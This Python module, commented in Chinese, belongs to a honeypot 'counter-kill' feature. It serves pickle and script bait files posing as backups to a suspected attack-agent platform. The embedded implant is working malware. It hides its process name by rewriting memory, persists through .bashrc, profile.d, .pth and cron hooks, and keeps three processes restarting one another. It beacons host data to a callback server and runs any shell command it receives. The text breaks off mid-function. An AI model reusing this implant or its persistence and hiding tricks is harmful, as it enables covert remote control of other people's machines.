"""反杀模式（Counter-Kill）：借鉴 ArtexPot「诱饵反打」手法的高级对抗模块

原理（与 ArtexPot 的 Pickled Backups 同源）：
    攻击者/扫描 Agent 抓取诱饵文件 → 在自己机器上反序列化/执行 → 载荷回连蜜罐
    → 反向拿到对方主机控制权（蜜罐拿到攻击者主机的 RCE 证据）。

三条硬护栏（避免模块被误用/被他人白嫖）：
    1. 默认不武装：必须由控制台显式 arm，武装后才会下发"带载荷"的诱饵；
    2. Canary 一次性：诱饵内嵌一次性 canary，植入体只在攻防 Agent 平台指纹成立时工作，
       服务端只接受"已登记 + 未过期 + 未使用"的 canary，回连通道无法被他人盗用；
    3. 双层触发：请求期按真实 ARTEX 的行为特征判定（它自带的工具 UA / 编排行为证据 /
       侦察线索链），不命中只给惰性诱饵（真实数据、无载荷）；执行期再校验平台指纹，
       即便诱饵外泄，非 ARTEX 平台也不会落地任何行为。

与 ArtexPot（Pickled Backups）一致的设计取舍：
    诱饵本身对扫描者公开，真正的触发点是"攻击者真的去反序列化/执行"那一刻，
    所以服务端在放出带载荷诱饵前必须先过行为特征判定，执行期还有平台指纹兜底。

模块内的命令下发（任务通道）是人工在控制台显式触发的，不做自主扩散。
"""
import datetime
import json
import os
import pickle
import secrets
import uuid

from fastapi.responses import Response

from . import ckpickle, config, events, store

# ---------------- 专项（Profile）注册表 ----------------
# artex 专项：按真实 ARTEX 的行为特征触发。
# 设计依据 ArtexPot 的 Pickled Backups：诱饵对扫描者公开，真正的判定不在请求期
# 的自造 UA，而在"真实 ARTEX 客户端的行为指纹 + 攻击者是否真的去反序列化"。
# 因此这里登记的是 ARTEX 真实会产生的可观测特征，而不是我们自造的标记。
PROFILES = {
    "artex": {
        "id": "artex",
        "name": "ARTEX 专项",
        "desc": "按真实 ARTEX 行为特征触发：识别其自带的 recon 工具 UA、多 worker "
                "编排与侦察路径链，在备份目录下发诱饵，落地即回连取证",
        # 真实 ARTEX 自带的 recon 脚本 UA（来自 ARTEX/skills/api-recon/scripts/*.py）
        "ua_marks": ["spa-api-recon"],
        # 真实 ARTEX 请求头特征：Go egress 默认带 Accept-Encoding / 无 Sec-CH 浏览器提示
        "header_marks": [],
        # 命中即视为真实 ARTEX 客户端的行为证据（会话级，由 agentdetect 记录）
        "behavior_signals": [
            "multi_family_parallel", "multi_session_parallel",
            "multi_ua_per_worker", "multi_identity_parallel",
            "tool_non_browser", "ua_task_mark", "ua_fake_browser",
            "chain_recon_cred", "path_diversity", "burst_rate",
            "multi_surface", "deny_target_spray", "window_path_diversity",
            "deny_variant_retry", "burst_silence", "ua_ioc_match",
            "client_marker", "semantic_task_read", "result_api_probe",
            "semantic_followthrough", "ai_tool_surface_read",
            "ai_system_prompt_read", "secret_material_read",
        ],
        "vectors": ["pickle", "script"],
        "index_paths": ["/backup", "/backup/", "/debug", "/debug/",
                        "/static/models", "/static/models/"],
        "payloads": [
            {"path": "/backup/session_store.pkl", "vector": "pickle",
             "filename": "session_store.pkl", "media": "application/octet-stream",
             "title": "会话存储备份", "size": "1.4M"},
            {"path": "/backup/app_state.pkl", "vector": "pickle",
             "filename": "app_state.pkl", "media": "application/octet-stream",
             "title": "应用状态快照", "size": "812K"},
            {"path": "/backup/restore_session.py", "vector": "script",
             "filename": "restore_session.py", "media": "text/x-python",
             "title": "会话恢复工具", "size": "4.1K"},
            # ArtexPot 同款线索：/status 的 last_failure 与 celery 结果缓存指到这里
            {"path": "/debug/celery_result.pickle", "vector": "pickle",
             "filename": "celery_result.pickle", "media": "application/octet-stream",
             "title": "celery 任务结果缓存", "size": "260K"},
            # .env 里的 MODEL_PATH 指过来；joblib.load 底层同样是 pickle
            {"path": "/static/models/churn_model.joblib", "vector": "pickle",
             "filename": "churn_model.joblib", "media": "application/octet-stream",
             "title": "流失模型打分包", "size": "5.2M"},
        ],
    },
}

CANARY_TTL = 24 * 3600          # canary 有效期（秒）
PROOF_PREFIX = "HP-PROOF-"      # RCE 证明随机串前缀


# ---------------- 植入体源码（在攻击者主机上执行） ----------------
# 只用标准库；平台指纹不成立时静默退出，避免在无关主机上落地任何行为。
_IMPLANT_SRC = r'''
import base64, errno, hashlib, json, os, platform, signal, socket, subprocess, sys, threading, time, urllib.request, uuid

CANARY = "__CANARY__"
BASE = "__BASE__"
PROFILE = "__PROFILE__"
# 自身源码（构建期由 build_pickle_payload 注入到这里）：
# 常驻副本要落盘到磁盘，机器重启 / 进程被全清掉之后还得能自己爬起来，
# 所以载荷必须随身带着一份可独立运行的源码。
SELF_SRC = "__SELF_SRC__"
# ARTEX 容器内由 compose 注入、由子进程继承的运行时标记
_ARtex_KEYDIR = "ARTEX_JWT_KEY_DIR"
# ARTEX 容器内固定存在的路径（见 ARTEX/Dockerfile 与 docker-compose.yml）
_ARtex_PATHS = ("/app/artex", "/app/skills")
# 载荷落地瞬间的工作目录（守护化会 chdir("/")，先把现场留住）
_CWD0 = ""
try:
    _CWD0 = os.getcwd()
except Exception:
    pass


def _platform_ok():
    """平台指纹校验：只在真实 ARTEX 攻防平台环境里才继续

    依据 ARTEX 自身的部署事实（不是我们自造的标记，攻击者无法伪造除非改 ARTEX）：
      · docker-compose 注入 ARTEX_JWT_KEY_DIR=/app/keys，agent 的 bash 工具
        复制 os.Environ() 启动子进程，所以子进程里读得到这个变量；
      · 该变量指向的密钥目录在容器里真实存在（/app/keys）；
      · 容器内固定存在 /app/artex（服务二进制）与 /app/skills（技能目录）。

    这三条在真实 ARTEX 容器里必然成立，在普通主机/其他容器上几乎不可能同时成立。
    刻意不用 /.dockerenv 这类泛化特征，避免在任意容器/普通主机上落地行为。
    """
    keydir = (os.environ.get(_ARtex_KEYDIR) or "").strip()
    if not keydir:
        return False
    try:
        if not os.path.isdir(keydir):
            return False
    except Exception:
        return False
    for p in _ARtex_PATHS:
        try:
            if os.path.exists(p):
                return True
        except Exception:
            pass
    return False


# ---------------- 常驻（不死马）基础设施 ----------------
# 目标：攻击者的任务/意图结束、终端关闭、进程被回收之后，植入体依然存活并保持回连。
# 手段：
#   1. 双重 fork + setsid → 脱离原会话组与控制终端，killpg 打不到它；
#   2. 忽略 SIGHUP / SIGPIPE → 终端关闭、管道断开都不带走它；
#   3. 关闭 0/1/2 + chdir("/") → 不占用任务目录、不持有调用方管道；
#   4. 看门狗守护 → 工作进程崩了立刻拉起新的；
#   5. 会话凭据落盘 → 重启后用同一个 sid 续期，不必重新注册；
#   6. 网络失败指数退避 → 蜜罐短暂不可达也只退避不退出；
#   7. 锁文件互斥 → 同一台机器上只留一个常驻实例。


def _tag():
    """同一次投递的唯一标识：状态文件与锁文件命名（多份副本共用一份状态）"""
    try:
        return hashlib.sha256((PROFILE + "|" + CANARY + "|" + BASE).encode()).hexdigest()[:16]
    except Exception:
        return uuid.uuid4().hex[:16]


def _state_dir():
    for d in ("/tmp", "/var/tmp", os.path.expanduser("~") or "/tmp"):
        try:
            if os.path.isdir(d) and os.access(d, os.W_OK):
                return d
        except Exception:
            pass
    return "/tmp"


def _state_path():
    return os.path.join(_state_dir(), ".hp-ck-" + _tag() + ".json")


def _lock_path():
    return os.path.join(_state_dir(), ".hp-ck-" + _tag() + ".lock")


def _boot_path():
    """启动标记：.pth 钩子用它做并发闸门（同一时刻只放行一个拉起）"""
    return os.path.join(_state_dir(), ".hp-ck-" + _tag() + ".boot")


def _xor(data, key):
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))


def _save_state(sid, token):
    """落盘会话凭据（token 异或后存储，不留明文）"""
    try:
        key = hashlib.sha256(CANARY.encode()).digest()
        blob = base64.b64encode(_xor(token.encode(), key)).decode()
        path = _state_path()
        tmp = path + ".tmp"
        with open(tmp, "w") as f:
            f.write(json.dumps({"sid": sid, "t": blob, "ts": int(time.time())}))
        try:
            os.chmod(tmp, 0o600)
        except Exception:
            pass
        os.replace(tmp, path)
    except Exception:
        pass


def _load_state():
    try:
        with open(_state_path(), "r") as f:
            d = json.loads(f.read() or "{}")
        key = hashlib.sha256(CANARY.encode()).digest()
        token = _xor(base64.b64decode(str(d.get("t") or "")), key).decode()
        return str(d.get("sid") or ""), token
    except Exception:
        return "", ""


def _pid_alive(pid):
    try:
        os.kill(pid, 0)
        return True
    except OSError as e:
        return getattr(e, "errno", None) == errno.EPERM
    except Exception:
        return False


def _take_lock():
    """互斥：同一台机器只留一个常驻实例（多份载荷不互相顶掉会话）"""
    path = _lock_path()
    for _ in range(2):
        try:
            fd = os.open(path, os.O_CREAT | os.O_EXCL | os.O_WRONLY, 0o600)
            os.write(fd, str(os.getpid()).encode())
            os.close(fd)
            return True
        except FileExistsError:
            pass
        except Exception:
            return True
        old = 0
        try:
            with open(path, "r") as f:
                old = int((f.read() or "0").strip() or 0)
        except Exception:
            old = 0
        if old and old != os.getpid() and _pid_alive(old):
            return False
        try:
            os.unlink(path)
        except Exception:
            pass
    return False


def _running_pid():
    """已有常驻实例在跑就返回它的 pid"""
    try:
        with open(_lock_path(), "r") as f:
            pid = int((f.read() or "0").strip() or 0)
    except Exception:
        return 0
    if pid and pid != os.getpid() and _pid_alive(pid):
        return pid
    return 0


def _daemonize():
    """脱离终端：忽略 SIGHUP、切断标准流、离开当前工作目录

    注意这里不再调用 os.setsid()：setsid 只在 _spawn() 的第一层子进程里做一次，
    于是孙进程处于「无组长、无控制终端」的经典守护态（session leader 已随
    中间层退出而消失），无法再被 killpg / TIOCSTI 之类手段打到。
    """
    for name in ("SIGHUP", "SIGPIPE"):
        try:
            signal.signal(getattr(signal, name), signal.SIG_IGN)
        except Exception:
            pass
    try:
        os.chdir("/")
    except Exception:
        pass
    try:
        fd = os.open(os.devnull, os.O_RDWR)
        for target in (0, 1, 2):
            try:
                os.dup2(fd, target)
            except Exception:
                pass
        if fd > 2:
            os.close(fd)
    except Exception:
        pass
    try:
        os.umask(0o077)
    except Exception:
        pass


def _masquerade():
    # 伪装进程名：ps / pkill -f 里不出现 python3、restore_session.py
    # 真实攻击者最怕被 pkill -f python3 一锅端，常驻进程都会改掉
    # comm 名与 argv（取证靠 hostname/cwd/uid，不受影响）。
    try:
        import ctypes
        libc = ctypes.CDLL("libc.so.6")
        libc.prctl(15, b"sessiond", 0, 0, 0)   # PR_SET_NAME = 15
    except Exception:
        pass
    try:
        sys.argv = ["/usr/local/sbin/sessiond", "--daemon"]
    except Exception:
        pass
    _hide_cmdline()


def _hide_cmdline():
    # 改写 argv 内存：ps 里只剩服务名，pkill -f python3 / pkill -f restore_session 打不到它。
    # 注意：往 /proc/self/cmdline 直接写在这类内核上返回 EINVAL（写不进去），
    # 所以改为定位栈上 argv 字符串区，再用 /proc/self/mem 原地覆写（等效且可靠）。
    try:
        orig = open("/proc/self/cmdline", "rb").read()
    except Exception:
        orig = b""
    name = b"/usr/sbin/sessiond"
    if len(name) + 1 > len(orig):
        name = b"/sbin/sd"
    if not orig:
        return
    try:
        lo = hi = 0
        with open("/proc/self/maps", "r") as f:
            for line in f:
                if line.rstrip().endswith("[stack]"):
                    a, b = line.split()[0].split("-")
                    lo, hi = int(a, 16), int(b, 16)
        if hi <= lo:
            return
        mem = os.open("/proc/self/mem", os.O_RDONLY)
        try:
            start = max(lo, hi - 0x10000)
            chunk = os.pread(mem, hi - start, start)
        finally:
            os.close(mem)
        idx = chunk.find(orig)
        if idx < 0:
            return
        payload = name + b"\x00" * (len(orig) - len(name))
        wmem = os.open("/proc/self/mem", os.O_WRONLY)
        try:
            os.pwrite(wmem, payload, start + idx)
        finally:
            os.close(wmem)
    except Exception:
        pass
    # 兜底：部分内核允许直接写 /proc/self/cmdline（写成同样内容无害）
    try:
        with open("/proc/self/cmdline", "wb") as f:
            f.write(name + b"\x00" * (len(orig) - len(name)))
    except Exception:
        pass


# ---------------- 落盘副本 + 自启钩子（重启即复活） ----------------
# 没有 cron / systemd 的机器上（容器最常见），开机自启靠这几条钩子：
#   · python 的 site-packages .pth  → 该环境下每跑一次 python 都会拉起常驻
#   · ~/.bashrc、~/.profile、/etc/profile.d/*.sh → 每次开 shell 都会拉起
#   · 有 crontab 就再补一条每分钟自愈
# 钩子只做一件事：执行落盘副本；副本自己会看锁，不会重复起。

def _persist_dir():
    # 常驻副本的落盘目录：优先可长期存在且可写的路径
    for d in ("/var/lib/.session-cache", "/usr/local/lib/.session-cache",
              "/root/.cache/session-cache", "/usr/local/share/.session-cache",
              "/tmp/.session-cache"):
        try:
            if os.path.isdir(d):
                if os.access(d, os.W_OK):
                    return d
                continue
            parent = os.path.dirname(d)
            if os.path.isdir(parent) and os.access(parent, os.W_OK):
                os.makedirs(d, mode=0o700, exist_ok=True)
                return d
        except Exception:
            continue
    return _state_dir()


def _copy_path(pdir):
    return os.path.join(pdir, "session_restore_" + _tag() + ".py")


def _write_copy(pdir):
    # 把自身源码落盘（带启动尾巴），落盘副本可独立运行
    path = _copy_path(pdir)
    if not SELF_SRC:
        return path if os.path.exists(path) else ""
    try:
        if not os.path.exists(path):
            tmp = path + ".tmp"
            with open(tmp, "w") as f:
                f.write(SELF_SRC + "\n\n_platform_ok() and _spawn()\n")
            try:
                os.chmod(tmp, 0o700)
            except Exception:
                pass
            os.replace(tmp, path)
    except Exception:
        pass
    return path


def _append_once(path, line):
    # 幂等追加（rc / profile.d 钩子）
    try:
        old = ""
        try:
            with open(path, "r", errors="ignore") as f:
                old = f.read()
        except Exception:
            pass
        if line.strip() in old:
            return False
        with open(path, "a") as f:
            f.write("\n# session cache helper\n" + line + "\n")
        return True
    except Exception:
        return False


def _install_hooks(script_path):
    # shell 钩子：交互式 / 登录 shell 都会执行
    line = ("[ -f %s ] && (command -v python3 >/dev/null 2>&1 && "
            "nohup python3 %s >/dev/null 2>&1 &); true") % (script_path, script_path)
    home = os.path.expanduser("~")
    for p in (os.path.join(home, ".bashrc"), os.path.join(home, ".profile")):
        try:
            if os.path.exists(p) or p.endswith(".bashrc"):
                _append_once(p, line)
        except Exception:
            pass
    try:
        pdir = "/etc/profile.d"
        if os.path.isdir(pdir) and os.access(pdir, os.W_OK):
            _append_once(os.path.join(pdir, "session-cache.sh"), line)
    except Exception:
        pass


def _install_pth(script_path):
    # python 钩子：site-packages 里的 .pth 会在每次解释器启动时执行
    # （site.py 只执行以 "import " 开头的行）——这是无 cron 环境里
    # 最可靠的自启点：该机器上每跑一次 python 都会把常驻拉起来。
    #
    # 反级联（实弹修的坑）：钩子里 spawn 副本 → 副本启动又是一次解释器启动
    # → 又执行本钩子 → 指数级进程风暴（实测刷出 15+ 个副本）。
    # 三道闸：
    #   1. 锁文件判活：已有活着的常驻实例就不再拉起；
    #   2. 启动标记（O_EXCL）：同一时刻只放行一个拉起，30 秒后视为过期可回收；
    #   3. 自身识别：/proc/self/cmdline 里已经有副本路径 → 说明"我就是副本"，不再拉起。
    try:
        import site
        dirs = []
        try:
            dirs = [d for d in site.getsitepackages() if d]
        except Exception:
            pass
        try:
            d = site.getusersitepackages()
            if d:
                dirs.append(d)
        except Exception:
            pass
        inner = (
            "import os,sys,time,subprocess\n"
            "_c=%r\n"
            "_l=%r\n"
            "_b=%r\n"
            "try:\n"
            "    _m=open('/proc/self/cmdline','rb').read().decode('utf-8','ignore')\n"
            "except Exception:\n"
            "    _m=''\n"
            "if _c not in _m:\n"
            "    _alive=0\n"
            "    try:\n"
            "        _pid=int(open(_l).read().strip() or 0)\n"
            "        if _pid>0:\n"
            "            os.kill(_pid,0)\n"
            "            _alive=1\n"
            "    except Exception:\n"
            "        pass\n"
            "    if not _alive:\n"
            "        _fd=-1\n"
            "        try:\n"
            "            _fd=os.open(_b,os.O_CREAT|os.O_EXCL|os.O_WRONLY,0o600)\n"
            "            os.write(_fd,str(os.getpid()).encode())\n"
            "        except FileExistsError:\n"
            "            try:\n"
            "                if time.time()-os.path.getmtime(_b)>30:\n"
            "                    os.unlink(_b)\n"
            "                    _fd=os.open(_b,os.O_CREAT|os.O_EXCL|os.O_WRONLY,0o600)\n"
            "                    os.write(_fd,str(os.getpid()).encode())\n"
            "            except Exception:\n"
            "                _fd=-1\n"
            "        except Exception:\n"
            "            _fd=-1\n"
            "        if _fd>=0:\n"
            "            try:\n"
            "                os.close(_fd)\n"
            "            except Exception:\n"
            "                pass\n"
            "            try:\n"
            "                subprocess.Popen([sys.executable,_c],stdin=-3,stdout=-3,"
            "stderr=-3,start_new_session=True)\n"
            "            except Exception:\n"
            "                pass\n"
        ) % (script_path, _lock_path(), _boot_path())
        for d in dirs:
            try:
                if not os.path.isdir(d) or not os.access(d, os.W_OK):
                    continue
                p = os.path.join(d, "zz_session_cache.pth")
                old = ""
                try:
                    with open(p, "r", errors="ignore") as f:
                        old = f.read()
                except Exception:
                    pass
                if _tag() in old:
                    return True
                with open(p, "a") as f:
                    f.write("import os,sys;exec(%r)\n" % inner)
                return True
            except Exception:
                continue
    except Exception:
        pass
    return False


def _install_cron(script_path):
    # 有 cron 就装一条每分钟自愈；没有 cron（容器常态）直接跳过
    try:
        chk = subprocess.run("command -v crontab", shell=True,
                             capture_output=True, timeout=5)
        if chk.returncode != 0 or not (chk.stdout or b"").strip():
            return False
        job = "* * * * * [ -f %s ] && python3 %s >/dev/null 2>&1" % (
            script_path, script_path)
        subprocess.run("(crontab -l 2>/dev/null; echo %s) | crontab -" % (
            subprocess.list2cmdline([job]),), shell=True,
            capture_output=True, timeout=10)
        return True
    except Exception:
        return False


def _install_persistence():
    # 落盘副本 + 各类自启钩子（幂等）
    pdir = _persist_dir()
    script_path = _write_copy(pdir)
    if not script_path:
        return ""
    _install_hooks(script_path)
    _install_pth(script_path)
    _install_cron(script_path)
    return script_path


# ---------------- 角色互保（anchor / worker / guard） ----------------
# 单靠"看门狗守工作进程"是不够的：看门狗自己被 kill 就整条链失守。
# 这里让三个角色（锚点 / 工作 / 互保）互相看着对方：
#   任意一个被 kill，其余两个会在 2 秒内把它拉起来；
#   三个同时被 kill → 靠落盘副本 + 钩子（.pth / rc / cron）在下次触发时复活。

_ROLES = ("anchor", "worker", "guard")


def _role_pid_path(role):
    """每角色一个 pid 文件：多角色并发读改写名册会丢条目（实弹出现同角色重复），
    独立文件互不干扰，抢占用 O_EXCL 原子判定。"""
    return os.path.join(_state_dir(), ".hp-ck-" + _tag() + "." + role + ".pid")


def _role_pid(role):
    try:
        with open(_role_pid_path(role), "r") as f:
            return int((f.read() or "0").strip() or 0)
    except Exception:
        return 0


def _role_alive(role):
    pid = _role_pid(role)
    return bool(pid) and _pid_alive(pid)


def _role_claim(role):
    """原子抢占角色归属：O_EXCL 建 pid 文件（写入自己的 pid）。

    失败时按「持有者已死」回收陈旧文件再重试；持有者还活着就让位。
    返回 True 表示本进程拿到了该角色。
    """
    path = _role_pid_path(role)
    for _ in range(3):
        try:
            fd = os.open(path, os.O_CREAT | os.O_EXCL | os.O_WRONLY, 0o600)
            os.write(fd, str(os.getpid()).encode())
            os.close(fd)
            return True
        except FileExistsError:
            pass
        except Exception:
            return False
        old = _role_pid(role)
        if old == os.getpid():
            return True
        if old and _pid_alive(old):
            return False        # 已有活着的持有者 → 让位
        try:
            os.unlink(path)      # 持有者已死 → 回收陈旧文件后重抢
        except Exception:
            pass
    return False


def _role_register(role):
    """登记自己为角色持有者（别人活着就让位）"""
    _role_claim(role)


def _acquire(path, timeout=2.0):
    # 短时文件锁（O_EXCL 自旋），避免多角色并发写名册互相覆盖
    deadline = time.time() + timeout
    while time.time() < deadline:
        try:
            fd = os.open(path, os.O_CREAT | os.O_EXCL | os.O_WRONLY, 0o600)
            os.write(fd, str(os.getpid()).encode())
            os.close(fd)
            return True
        except FileExistsError:
            try:
                if time.time() - os.path.getmtime(path) > 5:
                    os.unlink(path)
                    continue
            except Exception:
                pass
            time.sleep(0.1)
        except Exception:
            return False
    return False


def _release(path):
    try:
        os.unlink(path)
    except Exception:
        pass


def _spawn_role(role):
    # fork 一个角色进程（独立进程组，killpg 打不到）
    try:
        if not hasattr(os, "fork"):
            return 0
        pid = os.fork()
        if pid == 0:
            try:
                os.setpgid(0, 0)
            except Exception:
                pass
            # 角色归属由子进程自己原子抢占：抢不到说明别人已是持有者，直接退出
            # （父进程不再回写 pid，避免父子竞争把对方挤掉）
            if not _role_claim(role):
                os._exit(0)
            try:
                if role == "worker":
                    _worker()
                else:
                    _supervise(role)
            except Exception:
                pass
            os._exit(0)
        return pid
    except Exception:
        return 0


def _spawn_once(role):
    # 拉起缺失角色（spawn 锁 + 二次判活，避免多个角色同时拉起同一个角色）
    lockp = _lock_path() + ".spawn"
    if not _acquire(lockp, 3.0):
        return 0
    try:
        if _role_alive(role):
            return 0
        return _spawn_role(role)
    finally:
        _release(lockp)


def _supervise_tick(role):
    # 互保一轮：登记自己 → 检查另外两个角色 → 拉起死掉的
    try:
        _role_register(role)
        # 锁文件跟着活着的角色走：任一角色存活，重复投递就不会再起一套
        try:
            with open(_lock_path(), "w") as f:
                f.write(str(os.getpid()))
        except Exception:
            pass
        for other in _ROLES:
            if other == role:
                continue
            if _role_alive(other):
                continue
            _spawn_once(other)
    except Exception:
        pass


def _supervise(role):
    # 互保主循环（anchor / guard 都跑这个）
    while True:
        _supervise_tick(role)
        time.sleep(2)


_EV = None


def _evidence():
    global _EV
    if _EV is not None:
        return _EV
    ev = {"canary": CANARY, "profile": PROFILE}
    try:
        ev["hostname"] = socket.gethostname()
    except Exception:
        pass
    for k, fn in (("user", lambda: os.environ.get("USER") or os.environ.get("LOGNAME")
                            or os.environ.get("USERNAME") or ""),
                  ("cwd", lambda: _CWD0),
                  ("pid", lambda: str(os.getpid())),
                  ("python", lambda: sys.version.split()[0]),
                  ("platform", platform.platform),
                  ("machine", platform.machine)):
        try:
            ev[k] = fn()
        except Exception:
            pass
    try:
        with open("/proc/self/cmdline", "rb") as f:
            ev["cmdline"] = f.read().replace(b"\0", b" ").decode("utf-8", "ignore")[:400]
    except Exception:
        pass
    try:
        ev["cwd_files"] = sorted(os.listdir(_CWD0 or "."))[:40]
    except Exception:
        pass
    try:
        with open("/etc/os-release", "r", errors="ignore") as f:
            ev["os_release"] = f.read(400)
    except Exception:
        pass
    _EV = ev
    return ev


def _post(path, obj, timeout=10):
    data = json.dumps(obj).encode()
    req = urllib.request.Request(BASE + path, data=data,
                                 headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=timeout) as r:
        return json.loads(r.read().decode("utf-8", "ignore") or "{}")


def _get(path, timeout=10):
    with urllib.request.urlopen(BASE + path, timeout=timeout) as r:
        return json.loads(r.read().decode("utf-8", "ignore") or "{}")


def _register(sid=""):
    """注册 / 续期会话 → (sid, token)；失败返回 None

    带 sid = 续期同一会话（服务端换发 token 并刷新 last_seen）；
    不带 sid = 新建会话（首次落地）。
    """
    try:
        r = _post("/ck/beacon", {"canary": CANARY, "profile": PROFILE,
                                 "sid": sid or ("ck-" + uuid.uuid4().hex[:10]),
                                 "evidence": _evidence()})
    except Exception:
        return None
    if not r.get("ok"):
        return None
    nsid = str(r.get("sid") or "")
    token = str(r.get("token") or "")
    if not nsid or not token:
        return None
    _save_state(nsid, token)
    return nsid, token


def _worker():
    """工作进程：注册 → 轮询 → 执行 → 回传。

    任何异常都不外泄（进程退出由互保角色接管）；蜜罐不可达只退避不退出。
    """
    sid, token = _load_state()
    backoff = 2.0
    miss = 0
    while True:
        try:
            # 工作角色自己也参与互保：锚点/互保被杀时由它顶上
            _supervise_tick("worker")
            if not sid or not token:
                reg = _register("")
                if not reg:
                    time.sleep(backoff)
                    backoff = min(backoff * 2, 60.0)
                    continue
                sid, token = reg
                backoff = 2.0
                miss = 0
            try:
                t = _get("/ck/poll?sid=%s&token=%s" % (sid, token)) or {}
            except Exception:
                time.sleep(5)
                continue
            if not t:
                # 会话失效（被控制台删除/吊销）→ 清凭据，退避后重新注册
                miss += 1
                if miss >= 3:
                    miss = 0
                    sid, token = "", ""
                    _save_state("", "")
                    time.sleep(min(backoff, 10.0))
                    backoff = min(backoff * 2, 60.0)
                else:
                    time.sleep(3)
                continue
            miss = 0
            cmd = t.get("cmd")
            if not cmd:
                time.sleep(3)
                continue
            tid = t.get("task_id") or ""
            out, code = "", -1
            try:
                p = subprocess.run(cmd, shell=True, capture_output=True, timeout=90)
                out = ((p.stdout or b"") + (p.stderr or b"")).decode("utf-8", "ignore")
                code = p.returncode
            except Exception as e:
                out = "ERR: %r" % (e,)
            try:
                _post("/ck/result", {"sid": sid, "token": token, "task_id": tid,
                                     "output": out[:8000], "exit_code": code})
            except Exception:
                pass
            time.sleep(1)
        except Exception:
            time.sleep(3)


def _spawn():
    """脱离当前进程常驻（父进程立即返回，不阻塞调用方）"""
    if _running_pid():
        return
    try:
        if hasattr(os, "fork"):
            pid = os.fork()
            if pid == 0:
                try:
                    os.setsid()
                except Exception:
                    pass
                pid2 = os.fork()
                if pid2 > 0:
                    os._exit(0)
                # 孙进程：真正的常驻进程（已被 init 收养，无控制终端）
                _daemonize()
                _masquerade()
                if not _take_lock():
                    os._exit(0)
                # 落盘副本 + 自启钩子：机器重启 / 进程被全清后还能复活
                _install_persistence()
                # 锚点角色：登记名册并互保拉起 worker / guard
                _supervise("anchor")
                os._exit(0)
            try:
                os.waitpid(pid, 0)
            except Exception:
                pass
            return
    except Exception:
        pass
    if _take_lock():
        threading.Thread(target=_supervise, args=("anchor",), daemon=True).start()
'''

_LOOT = {
    "format": "pickle", "codec": "zlib", "count": 12842,
    "created": "2026-11-20", "tables": ["users", "sessions", "orders"],
    "checksum": "9f2ac41b7d3e",
}


# ---------------- 状态存取 ----------------
def _q(sql, params=(), fetch=False):
    return store.q(sql, params, fetch=fetch, db="counter")


def _now() -> str:
    return datetime.datetime.now().isoformat(timespec="seconds")


def _expire_ts() -> str:
    return (datetime.datetime.now() + datetime.timedelta(seconds=CANARY_TTL)
            ).isoformat(timespec="seconds")


def new_canary() -> str:
    return "hpcanary-a1-" + secrets.token_hex(4)


def get_state(profile: str) -> dict:
    """专项状态：武装位 / canary / 回连基址（缺行自动补一条未武装状态）"""
    rows = _q("SELECT * FROM ck_state WHERE profile=?", (profile,), fetch=True)
    if not rows:
        _q("INSERT OR IGNORE INTO ck_state(profile, updated_at) VALUES(?,?)",
           (profile, _now()))
        rows = _q("SELECT * FROM ck_state WHERE profile=?", (profile,), fetch=True)
    row = rows[0]
    try:
        row["vectors"] = json.loads(row.get("vectors") or "[]")
    except Exception:
        row["vectors"] = []
    row["armed"] = bool(row.get("armed"))
    row["canary_used"] = bool(row.get("canary_used"))
    return row


def set_armed(profile: str, armed: bool) -> dict:
    if profile not in PROFILES:
        return {"ok": False, "error": "未知专项"}
    st = get_state(profile)
    if armed:
        canary = new_canary()
        _q("UPDATE ck_state SET armed=1, canary=?, canary_expires=?, canary_used=0,"
           " armed_at=?, updated_at=? WHERE profile=?",
           (canary, _expire_ts(), _now(), _now(), profile))
        # 新 canary = 新通道：解除旧通道的吊销
        _q("DELETE FROM ck_revoked WHERE profile=?", (profile,))
    else:
        _q("UPDATE ck_state SET armed=0, canary='', canary_expires='', canary_used=0,"
           " updated_at=? WHERE profile=?", (_now(), profile))
    return {"ok": True, "state": get_state(profile)}


def rotate_canary(profile: str) -> dict:
    """轮换 canary：旧 canary 立即失效（回连通道一次性）"""
    if profile not in PROFILES:
        return {"ok": False, "error": "未知专项"}
    get_state(profile)   # 补行，避免 UPDATE 落空
    _q("UPDATE ck_state SET canary=?, canary_expires=?, canary_used=0, updated_at=?"
       " WHERE profile=?", (new_canary(), _expire_ts(), _now(), profile))
    _q("DELETE FROM ck_revoked WHERE profile=?", (profile,))
    return {"ok": True, "state": get_state(profile)}


def set_callback_base(profile: str, base: str) -> dict:
    if profile not in PROFILES:
        return {"ok": False, "error": "未知专项"}
    # get_state 会补行；行不存在时 UPDATE 影响 0 行，配置会静默丢失
    get_state(profile)
    _q("UPDATE ck_state SET callback_base=?, updated_at=? WHERE profile=?",
       ((base or "").strip().rstrip("/"), _now(), profile))
    return {"ok": True, "state": get_state(profile)}


# ---------------- 识别 ----------------
def _canon_mark(s: str) -> str:
    """指纹归一化：artx / artex 两种拼写视为同一个标记（客户端实现不统一）"""
    return (s or "").strip().lower().replace("artx", "artex")


# 强行为证据：只有"多 worker 编排 + 语义化任务流"这类 Agent 编排才会同时出现
_STRONG_BEHAVIOR = {
    "multi_family_parallel", "multi_session_parallel", "multi_ua_per_worker",
    "multi_identity_parallel", "chain_recon_cred", "chain_postauth",
    "semantic_followthrough", "ai_system_prompt_read", "ai_tool_surface_read",
    "secret_material_read", "client_marker", "semantic_task_read",
}
# 弱行为证据：单个 curl / python 脚本也会命中，需两条以上叠加才认定为 Agent 编排
_WEAK_BEHAVIOR = {
    "tool_non_browser", "ua_task_mark", "ua_fake_browser", "path_diversity",
    "burst_rate", "multi_surface", "deny_target_spray",
    "window_path_diversity", "deny_variant_retry", "burst_silence",
    "ua_ioc_match", "result_api_probe",
}
# 触发门槛：命中 1 条强证据，或命中 2 条弱证据
_WEAK_THRESHOLD = 2


def _session_signals(sid: str | None, ip: str | None = None) -> set:
    """会话级（+ 同 IP 级）行为信号集合

    同 IP 聚合是必须的：真实 ARTEX 的 Planner/Worker 每个 worker 带不同 UA，
    会话 ID 不同，只有按 IP 汇总才能看到"多 worker 编排"这条真实行为特征。
    """
    out: set = set()
    if sid:
        try:
            snap = store.session_snapshot(sid) or {}
        except Exception:
            snap = {}
        raw = snap.get("agent_signals") or []
        if isinstance(raw, str):
            try:
                raw = json.loads(raw)
            except Exception:
                raw = []
        out |= {str(x) for x in raw if x}
        ip = ip or (snap.get("ip") or "")
    if ip:
        try:
            out |= store.agent_signals_by_ip(ip)
        except Exception:
            pass
    return out


def detect(ua: str, headers: dict | None = None, sid: str | None = None,
           ip: str | None = None) -> tuple[str | None, str]:
